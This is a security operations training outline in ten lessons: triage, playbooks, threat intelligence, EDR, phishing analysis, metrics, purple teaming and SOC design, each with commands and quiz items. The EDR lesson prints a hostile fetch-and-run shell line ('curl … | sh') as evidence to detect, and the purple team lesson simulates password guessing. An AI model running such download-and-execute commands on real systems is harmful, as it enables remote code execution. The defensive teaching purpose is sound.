@@ 1 SOC tiers and workflows
== why
A security operations centre watches for attacks and responds. Work is layered: first-line analysts triage, second-line investigate, specialists hunt and improve detections. The layers exist so that urgent cases are not lost in noise.

```mermaid
flowchart LR
  alerts --> t1["Tier 1: triage"] -- escalate --> t2["Tier 2: investigate and contain"] -- escalate --> t3["Tier 3: hunt, forensics, engineering"]
  t3 -- improved rules --> alerts
```
== concepts
- **Event, alert and incident** — An event is something recorded, an alert is a rule asking for attention, and an incident is confirmed or likely harm needing response.
- **Case management** — The system of record holding evidence, actions, owner and status for each investigation.
- **Handover** — A written summary of open cases and watch items passed between shifts.
- **Escalation criteria** — Defined conditions that send a case upward, so the decision does not depend on an analyst's confidence.
- **SOAR** — Automation that enriches alerts and runs routine actions, freeing analysts for judgement.
== example
A ticket a second analyst can act on without asking questions:

| Field | Example |
|---|---|
| What fired | 30 failed logins then a success for `jsmith` |
| When (UTC) | 2026-03-02 10:14 to 10:17 |
| Source | 203.0.113.40 |
| Checked | no travel notice, IP not a company egress |
| Verdict and next step | suspected compromise; escalate, disable session |

```bash
$ grep 'jsmith' auth.log | grep -c 'Failed password'
30
```
== fail
**1. Each analyst handles the same alert differently.**

No playbook. Write the steps and keep them current.

**2. Escalations bounce back for missing facts.**

Use required fields.

**3. Night shift repeats day shift's work.**

No handover record. Keep status and next action on the case.
== real
Small organisations merge the tiers or buy them as a managed service; the handover discipline matters just as much.
== quiz
? Main job of tier 1?
+ Triage alerts and escalate what matters
- Write operating systems
- Approve budgets
- Replace firewalls
= They decide what deserves deeper work.
? Why record times in UTC?
+ Events from different systems line up
- It is shorter
- Logs require it by law everywhere
- It hides the location
= Mixed time zones distort the sequence.

@@ 2 Alert triage and prioritization
== why
There are more alerts than hours. Priority combines how serious the detected behaviour is with how important the affected asset and account are. Each alert ends as true positive, benign true positive (real but expected) or false positive.

```mermaid
flowchart LR
  a["alert"] --> e["enrich: asset, user, history, threat intel"] --> p{"priority"} --> d{"verdict"}
  d --> tp["escalate"]
  d --> bt["close with reason"]
  d --> fp["tune the rule"]
```
== concepts
- **Enrichment** — Adding context such as the asset owner, account type and prior cases before judging an alert.
- **Severity and priority** — Severity describes the detected behaviour; priority also weighs who and what it touched.
- **False negative** — Real malicious activity that raised no alert, found by hunting or testing rather than in the queue.
- **Alert fatigue** — Persistent noise leads analysts to skim, which is when a real case is closed by mistake.
- **Deduplication** — Grouping repeated alerts for the same entity into one case avoids parallel investigations.
== example
```bash
$ awk '/Failed password/ {for(i=1;i<=NF;i++) if($i=="from") c[$(i+1)]++} END {for(ip in c) print c[ip], ip}' auth.log | sort -rn | head -3
412 203.0.113.40
3 10.0.4.22
1 10.0.4.31
$ grep 'Accepted' auth.log | grep '203.0.113.40'
Mar  2 10:17:41 web-01 sshd[2211]: Accepted password for deploy from 203.0.113.40 port 51022 ssh2
```

Many failures are background noise on the internet; a success after them changes the priority completely.
== fail
**1. Alerts are closed to keep the queue short.**

Measure quality, not only speed, and review a sample of closures.

**2. A critical server's alert waits behind a test machine's.**

No asset importance. Tag assets and use it in priority.

**3. The same false positive every day.**

Tune the rule instead of closing it again.
== real
Analysts write one sentence of evidence for each verdict, so the next person can trust or challenge it.
== quiz
? Failed logins followed by a success from the same unknown address means?
+ Treat as likely compromise and escalate
- Always a false positive
- Close as noise
- Only a disk problem
= The success is the important event.
? What is a benign true positive?
+ The rule was right but the activity was expected
- The rule was wrong
- An attack that succeeded
- A missing log
= For example an approved scanner.

@@ 3 Playbooks and runbooks
== why
A playbook says how to handle a type of incident: the decisions, who is involved and the order. A runbook gives the exact steps for one action. Together they make response repeatable under stress.

```mermaid
flowchart TB
  start["suspected account takeover"] --> v{"user confirms activity?"}
  v -- yes --> close["close, note travel or new device"]
  v -- no --> c["contain: revoke sessions, reset, require MFA"] --> scope["check mail rules, new devices, other logins"] --> rec["recover and report"]
```
== concepts
- **Trigger** — The condition that starts a playbook, so analysts know which one applies.
- **Decision point** — A question with a defined branch for each answer, placed before any disruptive action.
- **Preconditions** — The access and approvals a step requires, checked before an incident rather than during one.
- **Session revocation** — Ending existing tokens and sessions, because a password reset alone may leave an attacker signed in.
- **Automation candidate** — A frequent, well-understood, reversible step that is safe to script.
== example
A runbook step states the command, the expected result and the undo:

```bash
$ sudo usermod --lock --expiredate 1 jsmith
$ sudo passwd -S jsmith
jsmith L 2026-02-11 0 99999 7 -1
$ sudo pkill -KILL -u jsmith
```

`L` shows the password is locked; expiring the account also blocks key-based logins. Undo with `usermod --unlock --expiredate ''`. Killing sessions destroys their memory, so capture anything needed first.
== fail
**1. Steps no longer match the system.**

Review after every use and on a schedule.

**2. The analyst needs approval and cannot find who gives it.**

Name the role and the backup in the playbook.

**3. Containment tips off the attacker before scope is known.**

Scope quickly, then contain all known footholds together when the case allows.
== real
Tabletop exercises expose missing permissions and phone numbers before a real night needs them.
== quiz
? Why lock and expire the account rather than only change the password?
+ Key-based logins are also blocked by expiry
- Password changes are impossible
- It deletes the user's files
- It encrypts the disk
= A password lock alone does not stop SSH keys.
? What should a runbook step include besides the command?
+ The expected result and how to undo it
- The analyst's salary
- Only a title
- The vendor's logo
= So the analyst knows it worked and can reverse it.

@@ 4 Threat intelligence feeds
== why
Threat intelligence is information about attackers: indicators such as addresses and file hashes, and, more durable, their techniques. Indicators expire quickly; techniques change slowly.

```mermaid
flowchart LR
  feeds --> dedup["normalise, score, expire"] --> siem["match against logs"] --> hit{"match"} --> inv["investigate in context"]
```
== concepts
- **Indicator of compromise** — An observable such as a domain or hash that suggests known malicious activity.
- **TTPs** — Tactics, techniques and procedures: how an attacker operates, which is costlier for them to change than indicators.
- **Confidence and expiry** — Each indicator carries how much it is trusted and when to stop matching it.
- **STIX and TAXII** — Standard formats and a transport for exchanging threat intelligence between tools.
- **Traffic Light Protocol** — Labels such as TLP:AMBER state how far shared information may be passed on.
== example
```bash
$ cat bad_ips.txt
203.0.113.40
198.51.100.7
$ grep -F -w -f bad_ips.txt proxy.log | head -2
2026-03-02T10:20:11Z 10.0.4.22 CONNECT 198.51.100.7:443 200
$ sha256sum suspicious.bin
3f1a...  suspicious.bin
```

`-F -w` matches the addresses as fixed whole words, so `.` is not treated as a wildcard. A match is a lead: shared hosting and reused addresses cause false hits.
== fail
**1. Floods of matches from an old feed.**

No expiry. Age indicators out.

**2. Blocking a shared address breaks a business service.**

Check what else it hosts before blocking.

**3. Sensitive files uploaded to a public scanning site.**

Uploads can be seen by others. Search by hash first.
== real
Reports mapped to MITRE ATT&CK techniques are used to check which behaviours you could currently detect.
== quiz
? Which ages fastest?
+ IP address indicators
- Attack techniques
- Your incident process
- Log formats
= Attackers change infrastructure cheaply.
? Why search a hash before uploading a file?
+ Uploading may disclose sensitive content
- Hashes run the file
- Uploads delete it
- Search is slower
= The hash reveals nothing about the content.

@@ 5 EDR and network detection
== why
Endpoint detection sees processes, files and connections on each machine; network detection sees traffic between them, including from devices with no agent. Each covers the other's blind spot.

```mermaid
flowchart LR
  ep["endpoint agent: process tree"] --> siem
  net["network sensor: flows, DNS, TLS names"] --> siem --> c["correlate by host and time"]
```
== concepts
- **Process lineage** — Parent and child relationships with command lines show how a program came to run.
- **Telemetry and detection** — Endpoint tools record activity continuously and raise alerts on behaviour, not only on known files.
- **Flow records** — Summaries of who talked to whom, when and how much, cheaper to retain than full packets.
- **Packet capture** — Full traffic bytes for detailed analysis, usually collected briefly or at key points.
- **Host isolation** — A response action that cuts the machine off from others to stop lateral movement.
== example
A process tree is often the clearest evidence:

```bash
$ ps -eo pid,ppid,user,cmd --forest | grep -B2 -A2 'curl'
  911     1 www-data /usr/sbin/nginx: worker process
 4120   911 www-data  \_ sh -c curl http://203.0.113.9/x | sh
$ sudo ss -tnp | grep 4125
ESTAB 0 0 10.0.4.22:41822 203.0.113.9:80 users:(("curl",pid=4125,fd=5))
$ sudo tcpdump -nn -i eth0 host 203.0.113.9 -c 3
```

A web server process starting a shell that downloads and runs a script is a strong sign of exploitation.
== fail
**1. Hosts with no agent are invisible.**

Compare the asset inventory with agents reporting.

**2. Encrypted traffic hides content.**

Use metadata: destination, server name, volume, timing.

**3. Isolating a host cut off the evidence collection.**

Use the EDR's isolation that keeps the management channel open.
== real
Analysts pivot from a network alert to the host's process data to learn which program made the connection.
== quiz
? nginx worker starting sh that downloads a script suggests?
+ Likely remote code execution through the web app
- Normal log rotation
- A DNS change
- A kernel update
= Web workers should not run shells.
? What can network detection see that EDR cannot?
+ Traffic from devices without an agent
- A process's memory
- File contents on disk
- Local user names only
= It watches the wire, not the host.

@@ 6 Phishing analysis
== why
Phishing remains a common way in. Analysis checks who really sent the message, where links go, what attachments do, and who else received or clicked it.

```mermaid
flowchart LR
  rep["user report"] --> hdr["headers: SPF, DKIM, DMARC"] --> url["links and attachments"] --> scope["who received, who clicked"] --> act["delete, block, reset"]
```
== concepts
- **SPF** — DNS record listing which servers may send for the envelope sender's domain.
- **DKIM** — A signature verified with a public key in DNS, showing the signed content was not changed since a domain signed it.
- **DMARC** — Requires SPF or DKIM to pass in alignment with the visible From domain and tells receivers what to do otherwise.
- **Look-alike domain** — A registered name that resembles yours through swapped characters or extra words.
- **Defanging** — Writing addresses as `hxxp://bad[.]example` in notes so nobody clicks them by accident.
== example
```bash
$ grep -i -E '^(from|reply-to|return-path|authentication-results)' -A1 report.eml
From: "IT Support" <helpdesk@examp1e.com>
Reply-To: reset@mail-example.net
Authentication-Results: mx.example.com; spf=pass smtp.mailfrom=examp1e.com; dkim=pass header.d=examp1e.com; dmarc=pass
$ dig +short TXT _dmarc.example.com
"v=DMARC1; p=reject; rua=mailto:dmarc@example.com"
```

Everything passes, because the attacker owns the look-alike domain `examp1e.com` (digit one). Authentication proves the domain, not that the domain is yours. Inspect links as text; never open them on your own machine.
== fail
**1. "DMARC passed, so it is safe."**

Read the actual domain.

**2. Only the reporter's copy was removed.**

Search all mailboxes for the sender, subject and URL.

**3. A user clicked and entered a password.**

Reset it, revoke sessions and check for new mail rules and MFA devices.
== real
Praise reporters, including those who clicked: early reports shorten the incident.
== quiz
? SPF, DKIM and DMARC pass for examp1e.com. What does that prove?
+ The message really came from that look-alike domain
- It came from your company
- The link is safe
- The attachment is clean
= Authentication is per domain.
? After a user submits credentials, what also needs checking?
+ Sessions, mail forwarding rules and MFA devices
- Only their wallpaper
- The printer queue
- Nothing after a password reset
= Attackers leave ways back in.

@@ 7 Escalation and comms
== why
A correct finding that reaches the wrong person late does little. Escalation criteria say when to wake someone; communication states facts, impact, actions and the next update time, without guessing.

```mermaid
flowchart LR
  an["analyst"] --> lead["incident lead"]
  lead --> tech["technical responders"]
  lead --> biz["business owner, legal, privacy"]
  lead --> out["regulators and customers when required"]
```
== concepts
- **Severity declaration** — Naming a level early sets who joins and how often updates go out, and it can be changed later.
- **Out-of-band channel** — A way to talk that does not depend on the accounts or network under suspicion.
- **Audience** — Responders need technical detail, leaders need impact and decisions, and customers need what affects them.
- **Need to know** — Limiting details protects the investigation and the people named in it.
- **Decision log** — Who decided what, when and on which information, which matters for later review.
== example
```bash
$ cat update-02.txt
SEV2 - account takeover (jsmith) - update 2, 11:00 UTC
Known: attacker signed in 10:17 from 203.0.113.40; sessions revoked 10:40.
Unknown: whether mail was read.
Impact: one mailbox so far.
Next: audit mailbox access. Next update 12:00 UTC.
```

Separating known from unknown stops early guesses from becoming official facts.
== fail
**1. Details are discussed on a compromised system.**

The attacker may read them. Use an agreed separate channel.

**2. A legal deadline is missed.**

Privacy was told too late. Some laws count in hours (GDPR allows 72 for notifying the authority).

**3. Leaders ask for updates constantly.**

No announced schedule.
== real
Contact lists and out-of-band channels are kept where they remain reachable if the directory or mail is down.
== quiz
? A good incident update separates?
+ What is known from what is not
- Teams by seniority
- Old and new logos
- Nothing
= It prevents speculation being acted on.
? Under GDPR, how long to notify the authority of a qualifying breach?
+ Within 72 hours of becoming aware
- Within a year
- Never
- Within 5 minutes
= Article 33, where the breach is likely to risk people's rights.

@@ 8 Metrics: MTTD, MTTR
== why
Mean time to detect runs from the start of malicious activity to detection; mean time to respond or recover from detection to resolution (define which). They show whether the SOC is improving, if measured honestly.

```mermaid
flowchart LR
  s["activity starts"] -- "time to detect" --> d["detected"] -- "time to contain" --> c["contained"] --> r["recovered"]
```
== concepts
- **Dwell time** — How long an attacker was present before discovery.
- **Time to acknowledge** — The delay between an alert firing and someone taking it, which reveals queue and staffing problems.
- **Median and percentiles** — The middle case and the slow tail describe skewed durations better than one average.
- **Definitions** — Each metric needs a stated start and stop event, or figures from different months are not comparable.
- **False positive rate** — The share of alerts that needed no action, tracked per rule to guide tuning.
== example
```bash
$ cat cases.csv
started,detected,contained
2026-03-01T01:00,2026-03-01T03:00,2026-03-01T04:00
2026-03-02T10:14,2026-03-02T10:20,2026-03-02T10:40
2026-02-01T00:00,2026-02-21T00:00,2026-02-21T06:00
$ python3 -c '
import csv,datetime as d,statistics as s
t=d.datetime.fromisoformat
h=[(t(r["detected"])-t(r["started"])).total_seconds()/3600 for r in csv.DictReader(open("cases.csv"))]
print("mean", round(s.mean(h),1), "median", round(s.median(h),1))'
mean 160.7 median 2.0
```

One long-undetected case dominates the mean. Report the median and the worst cases too.
== fail
**1. Numbers improve because tickets are closed faster.**

Pair speed with a quality review.

**2. The start time is unknown.**

Say so; do not use the alert time, which makes detection look instant.

**3. One average covers every severity.**

Split by severity.
== real
Teams use the longest cases to decide which log source or detection to add next.
== quiz
? Why report a median as well as a mean?
+ One extreme case can dominate the mean
- Medians are always larger
- Means cannot be calculated
- Auditors forbid means
= The two together describe the spread.
? MTTD measures from?
+ Start of the activity to its detection
- Detection to closure
- Hiring to onboarding
- Alert to lunch
= It is the time the attacker went unnoticed.

@@ 9 Purple team exercises
== why
In a purple team exercise attackers (red) and defenders (blue) work together: run a known technique, see what was logged and alerted, fix the gap, run it again.

```mermaid
flowchart LR
  pick["pick an ATT&CK technique"] --> run["execute safely"] --> see{"logged? alerted?"}
  see -- no --> fix["add logging or rule"] --> run
  see -- yes --> doc["record coverage"]
```
== concepts
- **Red and blue teams** — One performs the technique and the other reports what they observed, sharing results as they go.
- **Test case** — A technique, the exact action, the expected telemetry and the expected alert, written before running it.
- **Detection coverage** — A map of which techniques are prevented, alerted, only logged or invisible.
- **Emulation plan** — A sequence of techniques modelled on a relevant threat actor rather than picked at random.
- **Detection as code** — Rules kept in version control with sample events that tests replay after every change.
== example
With written permission, on a test host, simulate password guessing (T1110) with harmless failures:

```bash
$ for i in $(seq 1 6); do ssh -o BatchMode=yes nosuchuser@testhost true; done
nosuchuser@testhost: Permission denied (publickey,password).
$ ssh admin@testhost "sudo grep -c 'Invalid user nosuchuser' /var/log/auth.log"
6
```

The events exist. The next question is whether the SIEM received them and whether any rule fired. On Red Hat systems the file is `/var/log/secure`.
== fail
**1. The exercise triggers a real incident.**

Nobody was told. Agree scope, time window and contacts.

**2. A report is written and nothing changes.**

Each gap needs an owner.

**3. Detections work only for the exact command used.**

Test variations of the technique.
== real
Coverage is tracked per technique and retested after changes to logging or rules.
== quiz
? What is the goal of a purple team exercise?
+ Improve detection by working together
- Decide which team wins
- Break production
- Replace monitoring
= Each gap found is fixed and retested.
? What is needed before simulating an attack?
+ Authorisation, scope and a time window
- A public announcement
- Root on every system
- No notes
= Otherwise it is indistinguishable from an attack.

@@ 10 Enterprise SOC design
== why
Design starts from what must be protected and which attacks matter, then chooses log sources, detections, staffing hours and automation to match. Collecting everything without use cases costs money and finds little.

```mermaid
flowchart LR
  risk["crown jewels and threats"] --> uc["detection use cases"] --> logs["required log sources"] --> platform["SIEM / SOAR"] --> people["coverage hours and on-call"] --> measure
```
== concepts
- **Use case** — A specific threat scenario with its data, detection logic, owner and response.
- **Log source onboarding** — Collecting, parsing and checking the time and fields of a source before rules rely on it.
- **Retention tiers** — Recent data kept searchable and older data archived cheaply, set by investigation and legal needs.
- **Coverage model** — In-house, managed or follow-the-sun arrangements that decide who acts at night.
- **SIEM and SOAR** — The SIEM stores and correlates events; SOAR orchestrates the response steps across other tools.
== example
| Use case | Data needed | Response |
|---|---|---|
| Impossible travel sign-in | identity provider logs with location | confirm with user, revoke |
| New admin outside change window | directory audit, change calendar | verify, remove |
| Mass file encryption | EDR file events | isolate host |

```bash
$ cat volume.txt
source gb_per_day detections_using_it
firewall-debug 120 0
idp 3 14
```

The first source costs the most and feeds nothing.
== fail
**1. Coverage only in office hours while attacks are not.**

Arrange on-call or a managed service.

**2. A log source stops and nobody notices.**

Alert on silence.

**3. Automation disables an executive's account wrongly.**

Require approval for high-impact actions.
== real
A quarterly review drops unused data, adds sources for new systems and checks each use case still fires.
== quiz
? What should drive log collection?
+ The detection and investigation needs
- Whatever is largest
- Vendor defaults only
- Disk colour
= Data with no use is cost without benefit.
? A log source goes quiet. What should happen?
+ An alert on missing data
- Nothing, quiet is good
- Delete the rule
- Lower retention
= Silence can mean failure or tampering.
